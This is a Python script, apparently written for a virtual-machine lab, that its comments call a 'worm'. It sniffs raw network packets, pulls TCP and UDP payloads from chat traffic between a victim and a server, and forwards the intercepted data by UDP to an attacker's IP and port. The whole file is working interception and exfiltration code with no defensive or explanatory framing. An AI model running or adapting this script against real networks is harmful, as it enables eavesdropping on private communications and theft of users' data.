import socket, sys
from struct import *

# === CONFIGURATION ===
ATTACKER_IP = "192.168.150.128" # Change this to your Kali Linux VM IP
ATTACKER_PORT = 9999

VICTIM_IP = "192.168.150.131"
SERVER_IP = "192.168.150.129"

# Filter to only capture relevant chat traffic (update with your VM IPs)
TARGET_IPS = ["192.168.150.128", "192.168.158.131", "192.168.150.129"] 

def eth_addr(a):
    return ":".join(["{:02x}".format(val) for val in a])

def start_worm():
    # 1. Setup the forwarding socket (to send data to Attacker)
    forward_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    # 2. Setup the raw sniffing socket
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(3))
        print(f"Worm active. Sniffing and forwarding to {ATTACKER_IP}...")
    except socket.error as err:
        print(f"Socket error: {err}")
        return

    protocol_dict = {1: "ICMP", 6: "TCP", 17: "UDP"}

    while True:
        package, _ = s.recvfrom(65535)

        # Layer 2 (Ethernet)
        l2_header = package[:14]
        _, _, proto = unpack('!6s 6s H', l2_header)
        l3_packet = package[14:]

        # Layer 3 (IP)
        ip_header = l3_packet[:20]
        iph = unpack('!BBHHHBBH4s4s', ip_header)
        protocol = iph[6]
        source_addr = socket.inet_ntoa(iph[8])
        dest_addr = socket.inet_ntoa(iph[9])

        # Filter: Only process TCP or UDP from our target chat VMs
        if protocol in protocol_dict and source_addr == VICTIM_IP and dest_addr == SERVER_IP:
            
            # Layer 4 (Simplified Data Extraction)
            ihl = (iph[0] & 0x0F) * 4
            l4_segment = l3_packet[ihl:]
            
            data_to_send = b""
            if protocol == 6: # TCP
                tcph = unpack('!HHLLBBHHH', l4_segment[:20])
                data_offset = (tcph[4] >> 4) * 4
                data_to_send = l4_segment[data_offset:]
            elif protocol == 17: # UDP
                data_to_send = l4_segment[8:]

            # 3. EXFILTRATION: Forward data to Attacker if payload exists
            if len(data_to_send) > 0:
                # We prefix the data with the source IP so the attacker knows who sent it
                log_entry = f"[{source_addr} -> {dest_addr}] DATA: ".encode() + data_to_send
                forward_sock.sendto(log_entry, (ATTACKER_IP, ATTACKER_PORT))
                print(f"[Worm] Intercepted and forwarded {len(data_to_send)} bytes.")

if __name__ == '__main__':
    start_worm()